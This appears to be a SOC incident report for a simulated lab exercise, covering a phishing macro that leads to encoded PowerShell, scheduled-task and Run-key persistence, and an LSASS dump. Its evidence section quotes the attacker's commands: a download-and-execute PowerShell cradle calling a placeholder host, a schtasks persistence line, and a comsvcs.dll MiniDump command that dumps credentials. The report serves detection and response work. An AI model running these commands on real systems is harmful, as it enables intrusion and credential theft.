# Incident Report: IR-2026-001 — Phishing Macro to Encoded PowerShell, Persistence & LSASS Dump

| Field | Value |
| --- | --- |
| **Incident ID** | `IR-2026-001` |
| **Severity** | **CRITICAL** |
| **Status** | Contained (Simulated Lab Exercise) |
| **Affected Host(s)** | `WKSTN-FIN-01` |
| **Affected Account(s)** | `CORP\aarav.sharma` |
| **MITRE ATT&CK Techniques** | `T1003.001`, `T1053.005`, `T1059.001`, `T1547.001`, `T1566.001` |
| **Tactics Observed** | Credential Access, Execution, Initial Access, Persistence |
| **Alert Count** | 6 correlated alerts |
| **Report Generated** | 2026-12-25 06:53 UTC |

## 1. Executive Summary
During routine SIEM monitoring, **6 correlated detection(s)** fired involving WKSTN-FIN-01. Activity aligned with MITRE ATT&CK tactics (Credential Access, Execution, Initial Access, Persistence) and was classified as **CRITICAL** severity based on alert correlation and threat intelligence enrichment.

## 2. Attack Timeline
| Timestamp (UTC) | Alert ID | Rule / MITRE | Severity | Summary |
| --- | --- | --- | --- | --- |
| `2026-12-25T09:14:22Z` | `ALERT-004` | `SOC-T1566.001` (`T1566.001`) | **HIGH** | C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE spawned C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe under user CORP\aarav.sharma, strongly indicating a weaponized phishing attachment or macro. |
| `2026-12-25T09:14:22Z` | `ALERT-005` | `SOC-T1059.001` (`T1059.001`) | **HIGH** | PowerShell launched with obfuscated or hidden execution flags by CORP\aarav.sharma. |
| `2026-12-25T09:15:08Z` | `ALERT-007` | `SOC-T1053.005` (`T1053.005`) | **HIGH** | schtasks.exe created a scheduled task referencing a script or user-writable staging path. |
| `2026-12-25T09:15:44Z` | `ALERT-008` | `SOC-T1547.001` (`T1547.001`) | **HIGH** | Registry autorun key modified to launch binary from user-writable path: C:\Users\Public\updater.exe |
| `2026-12-25T09:17:12Z` | `ALERT-003` | `SOC-T1003.001` (`T1003.001`) | **CRITICAL** | Non-system process C:\Users\Public\procdump64.exe accessed lsass.exe with high-privilege mask 0x1fffff. |
| `2026-12-25T09:17:35Z` | `ALERT-002` | `SOC-T1003.001-COMSVCS` (`T1003.001`) | **CRITICAL** | rundll32.exe invoked comsvcs.dll MiniDump to dump process memory (classic LSASS credential-dumping technique). |

## 3. Evidence & Indicators of Compromise (IOCs)
| Type | Indicator | Threat Intel Verdict |
| --- | --- | --- |
| `file_path` | `C:\Users\Public\lsass.dmp` | review |
| `file_path` | `C:\Users\Public\procdump64.exe` | review |
| `ip` | `198.51.100.88` | malicious (score 96/100) |
| `domain` | `cdn-update-check.example` | malicious (score 84/100) |
| `file_path` | `C:\Users\Public\updater.exe` | review |

### Key Technical Evidence
- **`ALERT-004` (Office App Spawned powershell.exe on WKSTN-FIN-01):**
  - `Parent: C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`
  - `Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - `CommandLine: powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AYwBkAG4ALQB1AHAAZABhAHQAZQAtAGMAaABlAGMAawAuAGUAeABhAG0AcABsAGUALwBzAHQAYQBnAGUAMgAuAHAAcwAxACcAKQA=`
  - `Decoded PowerShell Payload: IEX (New-Object Net.WebClient).DownloadString('http://cdn-update-check.example/stage2.ps1')`
- **`ALERT-005` (Suspicious Encoded/Hidden PowerShell on WKSTN-FIN-01):**
  - `Parent: C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE`
  - `CommandLine: powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AYwBkAG4ALQB1AHAAZABhAHQAZQAtAGMAaABlAGMAawAuAGUAeABhAG0AcABsAGUALwBzAHQAYQBnAGUAMgAuAHAAcwAxACcAKQA=`
  - `Decoded PowerShell Payload: IEX (New-Object Net.WebClient).DownloadString('http://cdn-update-check.example/stage2.ps1')`
- **`ALERT-007` (Scheduled Task Persistence Created on WKSTN-FIN-01):**
  - `Parent: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - `CommandLine: schtasks.exe /create /tn "OneDriveSyncHelper" /tr "powershell.exe -W Hidden -File C:\Users\aarav.sharma\AppData\Local\Temp\sync.ps1" /sc onlogon /f`
- **`ALERT-008` (Registry Run Key Persistence on WKSTN-FIN-01):**
  - `Image: C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`
  - `TargetObject: HKCU\Software\Microsoft\Windows\CurrentVersion\Run\AudioDriverUpdate`
  - `Details: C:\Users\Public\updater.exe`
- **`ALERT-003` (LSASS Memory Access by procdump64.exe on WKSTN-FIN-01):**
  - `SourceImage: C:\Users\Public\procdump64.exe`
  - `TargetImage: C:\Windows\System32\lsass.exe`
  - `GrantedAccess: 0x1fffff`
- **`ALERT-002` (comsvcs.dll MiniDump LSASS Attempt on WKSTN-FIN-01):**
  - `Image: C:\Windows\System32\rundll32.exe`
  - `CommandLine: rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 648 C:\Users\Public\lsass.dmp full`

## 4. Correlated Phishing Email Analysis
- **Sample:** `phish_urgent_account.eml` — Verdict: **MALICIOUS_PHISH** (Risk Score: `100/100`)
  - **From:** `PayPal Security <alerts@paypa1-verify.example>` | **Reply-To:** `support-desk@invoice-secure-portal.example`
  - **Auth:** SPF=`fail`, DKIM=`fail`, DMARC=`fail`
  - Finding: SPF check returned 'fail'
  - Finding: DKIM check returned 'fail'
  - Finding: DMARC check returned 'fail'
  - Finding: From/Reply-To domain mismatch (paypa1-verify.example != invoice-secure-portal.example)
  - Finding: Phishing urgency/lure keywords detected: urgent, suspended, verify immediately, verify your password, within 24 hours, permanent termination, unusual login
  - Finding: Possible lookalike/typosquat sender domain: paypa1-verify.example
  - Finding: Double-extension macro/executable attachment: Invoice_Q4_2026.pdf.docm
  - Finding: Malicious domain(s) in threat intel: invoice-secure-portal.example, paypa1-verify.example
  - Finding: Malicious sender/relay IP(s) in threat intel: 192.0.2.77

## 5. Containment, Eradication & Recovery
- [ ] IMMEDIATELY isolate WKSTN-FIN-01.
- [ ] Delete/preserve dump artifact and initiate credential rotation for logged-on accounts.
- [ ] Hunt across all endpoints for comsvcs.dll MiniDump command lines.
- [ ] IMMEDIATELY isolate WKSTN-FIN-01 from the network.
- [ ] Rotate passwords & revoke Kerberos TGTs (consider double KRBTGT reset if DA exposed).
- [ ] Preserve memory dump and collect EDR timeline for IR investigation.
- [ ] Isolate endpoint WKSTN-FIN-01 via EDR.
- [ ] Locate the originating email/attachment and purge across all mailboxes.
- [ ] Block any associated C2 domains or IP addresses at DNS/proxy.
- [ ] Review decoded PowerShell payload and trace parent process tree.
- [ ] Block downloaded stage-2 domains/IPs and quarantine dropped scripts.
- [ ] Check for follow-on persistence or credential-access events.
- [ ] Inspect and remove unauthorized scheduled task via `schtasks /delete`.
- [ ] Collect and hash the referenced payload script.
- [ ] Audit endpoint for additional persistence mechanisms.
- [ ] Delete unauthorized Registry Run key value.
- [ ] Hash and quarantine the referenced binary/script.
- [ ] Check SIEM for prior execution or lateral movement.

## 6. Lessons Learned & Detection Tuning
- Verify benign baselines (e.g., Intune `IntuneWindowsAgent.exe` and Defender `MsMpEng.exe`) remain excluded by full signed path to prevent alert fatigue.
- Add automated SOAR blocking rules for high-confidence external brute-force IPs (>5 failures + threat intel match).
- Ensure MFA and passwordless/key-based SSH access are enforced across all exposed hosts.
